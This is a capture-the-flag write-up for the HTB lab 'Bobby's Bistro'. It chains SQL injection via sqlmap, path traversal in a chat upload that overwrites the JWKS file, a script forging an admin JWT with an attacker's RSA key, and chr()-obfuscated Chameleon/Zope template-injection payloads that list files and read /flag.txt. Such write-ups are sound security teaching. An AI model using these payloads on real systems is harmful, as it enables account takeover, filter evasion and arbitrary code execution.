
# HTB - Bobby's Bistro | Write-up

## 1. Introduction

**Machine:** Bobby's Bistro
**Operating System:** Linux  
**Difficulty:** Medium  
**Target IP:** `154.57.164.75:33505`

**Key techniques:** SQL Injection, Path Traversal via file upload, JWKS key confusion / forged RS256 token, Server-Side Template Injection (Chameleon/Zope).

### Attack chain

```
Nmap → Flask web app enumeration → JWT (RS256 / kid) analysis
     → SQLi in "token" parameter → dump users table
     → Chat file-upload path traversal → overwrite jwks.json
     → forge admin JWT signed with our own RSA key → account takeover
     → SSTI in Announcements (obfuscated payload) → read /flag.txt
```

---

## 1. Reconnaissance

### 1.1 Port scan

```bash
nmap -sV -sC -Pn -n -p 33505 154.57.164.75
```

![nmap scan result](images/nmap-scan.png)

The scan shows a single open port running a Python/Werkzeug web server named **"Bobby's Bistro"**.

### 1.2 Web application walkthrough

Browsing to the root page shows a main menu with a few buttons in the top-left corner:

![Main menu](images/main-menu.png)

Every feature requires authentication except **Register**, so a test account was created:

- Username: `tester1`
- Password: `tester1`

After logging in, additional menu items become available:

![Logged-in menu](images/logged-in-menu.png)

The **Profile** tab shows the current `Role`, `User ID` and `Username`:

![Profile page](images/profile-page.png)

---

## 2. JWT Analysis

Intercepting traffic with Burp Suite revealed that authentication/authorization is handled through a **JWT token stored in a cookie**:

![JWT cookie in Burp](images/jwt-cookie-burp.png)

Decoding the token shows it is signed with **RS256**, carries a `kid` header, and its payload contains a randomly generated `user_id`. Since RS256 is an asymmetric algorithm, the public key must be published somewhere for the server to verify signatures. Brute-forcing common paths revealed the JWKS endpoint:

```
http://154.57.164.75:33505/static/.well-known/jwks.json
```

![jwks.json discovered](images/jwks-json-discovered.png)

Further analysis showed the **Profile** page fetches its data via a background `POST /profile` request, submitting the token as a body parameter:

![POST /profile request](images/profile-post-request.png)

---

## 3. SQL Injection in the `token` parameter

Appending a single quote to the `token` value triggered a `500 Internal Server Error`, indicating the token is used unsanitized inside a SQL query server-side:

![SQL error triggered](images/sql-error-token-param.png)

This was confirmed and exploited with `sqlmap`:

```bash
sqlmap -u "http://154.57.164.75:33505/profile" \
  --data "token=<token>" \
  --cookie="auth_token=<auth_token>" \
  -p token -a
```

Three tables were recovered (`users`, `messages`, `announcements`); `users` was the relevant one:

![sqlmap users dump](images/sqlmap-users-dump.png)

| id | role | username |
|---|---|---|
| `4742c102-46b9-44b2-98cb-66af2b214616` | admin | bobby |
| `8028ca2a-2c19-4bd1-8f16-b2e6ac71f5e8` | chatter | tester1 |

Swapping the `user_id` inside our own JWT payload for the admin's ID did **not** work, since we cannot forge a valid RS256 signature without the private key. Cracking the admin password hash against `rockyou.txt` also failed. A different route to admin was needed.

---

## 4. Path Traversal via Chat File Upload

The **Chat** feature allows sending messages and attaching files:

![Chat upload feature](images/chat-upload-feature.png)

A test file `123.txt` was uploaded:

![File uploaded](images/file-uploaded-123txt.png)

Trying to open it from the chat returned **"File not found"**:

![File not found](images/file-not-found.png)

Inspecting the request, the server builds a path from the attachment's `filename` field. Injecting `../` into `filename=` to test for path traversal:

![Path traversal in upload request](images/path-traversal-request.png)

The path did change, but the file still wasn't reachable as `.txt` through that route:

![Still not found](images/path-changed-still-404.png)

---

## 5. JWKS Key Confusion → Admin Account Takeover

Since the application root is the `app/` directory, it was reasonable to assume `static/.well-known/jwks.json` lives inside it - and that the upload path traversal could be used to **overwrite that very file** with our own.

**Generate our own RSA key pair:**

```bash
mkdir jwks && cd jwks
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem
pip install jwcrypto pyjwt
```

**Build a `jwks.json` containing our public key**, reusing the original `kid`:

![Script generating jwks.json](images/generate-jwks-script.png)

Uploading this file through the chat path-traversal vulnerability, targeting `static/.well-known/jwks.json`, successfully **overwrote the server's original JWKS file**:

![jwks.json successfully replaced](images/jwks-json-overwritten.png)

**Forge an admin JWT**, signed with our own private key, using the admin's `user_id` recovered from the SQLi dump:

![Script signing admin JWT](images/sign-admin-jwt-script.png)

```python
import jwt
from datetime import datetime, timedelta, timezone

with open("private.pem", "r") as f:
    private_key = f.read()

payload = {
    "user_id": "4742c102-46b9-44b2-98cb-66af2b214616"
}

token = jwt.encode(
    payload,
    private_key,
    algorithm="RS256",
    headers={
        "kid": "b14ea9a57453515a2b0de185b82e79f5",
        "typ": "JWT"
    }
)
print(token)
```

Token generated:

![Token generated](images/forged-token-output.png)

Replacing `auth_token` in the browser's DevTools with this forged token confirmed we were now authenticated as **admin**:

![Logged in as admin](images/logged-in-as-admin.png)

---

## 6. Server-Side Template Injection (SSTI)

As admin, a new capability appeared: posting messages to **Announcements** (`/admin/announcements`):

![Announcements admin page](images/admin-announcements-page.png)

Viewing an announcement as a regular user, the content appeared to be rendered through a template engine:

![Templated announcement rendering](images/templated-announcement-render.png)

Testing confirmed SSTI, with the template engine executing **Chameleon/Zope TAL** expressions:

```html
<div tal:content="python:7*7"></div>
```

![SSTI confirmed: 7*7 = 49](images/ssti-confirmed-7x7.png)

A direct attempt to list files with:

```html
<div tal:content="python:__import__('os').listdir()"></div>
```

returned a `500 Internal Server Error` - likely a keyword/string filter. The payload was obfuscated using `chr()` concatenation to avoid the filter:

```html
<div tal:content=python:getattr(globals()
[chr(95)+chr(95)+chr(98)+chr(117)+chr(105)+chr(108)+chr(116)+chr(105)+chr(110)+chr(115)+chr(95)+chr(95)]
[chr(95)+chr(95)+chr(105)+chr(109)+chr(112)+chr(111)+chr(114)+chr(116)+chr(95)+chr(95)]
(chr(111)+chr(115)),chr(108)+chr(105)+chr(115)+chr(116)+chr(100)+chr(105)+chr(114))()></div>
```

![Obfuscated SSTI payload](images/obfuscated-ssti-payload.png)

This successfully listed the current working directory:

![Directory listing via SSTI](images/directory-listing-via-ssti.png)

```
['supervisord.log', 'supervisord.pid', '__pycache__', 'instance', 'keys',
 'static', 'uploads', '555.txt', 'Dockerfile', 'app.py', 'auth.py',
 'bot.py', 'build-docker.bat', 'build-docker.sh', 'models.py',
 'requirements.txt', 'templates']
```

---

## 7. Reading the Flag

Navigating the filesystem revealed `flag.txt` at the filesystem root (`/flag.txt`). It was read with the same obfuscation technique:

```html
<div tal:content='python:list(open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)+chr(46)+chr(116)+chr(120)+chr(116)))'></div>
```

![Payload reading /flag.txt](images/read-flag-payload.png)

**Flag:**

![Flag obtained](images/flag-obtained.png)

---

## Summary

| Step | Vulnerability | Impact |
|---|---|---|
| 1 | Unauthenticated enumeration | Discovered JWKS endpoint and RS256/`kid` usage |
| 2 | SQL Injection (`token` param) | Dumped `users` table, got admin `user_id` |
| 3 | Path Traversal (chat upload `filename`) | Arbitrary file write on the server |
| 4 | JWKS key confusion | Overwrote `jwks.json`, signed our own valid admin JWT |
| 5 | SSTI (Chameleon/Zope, `Announcements`) | Arbitrary Python execution → file read → flag |
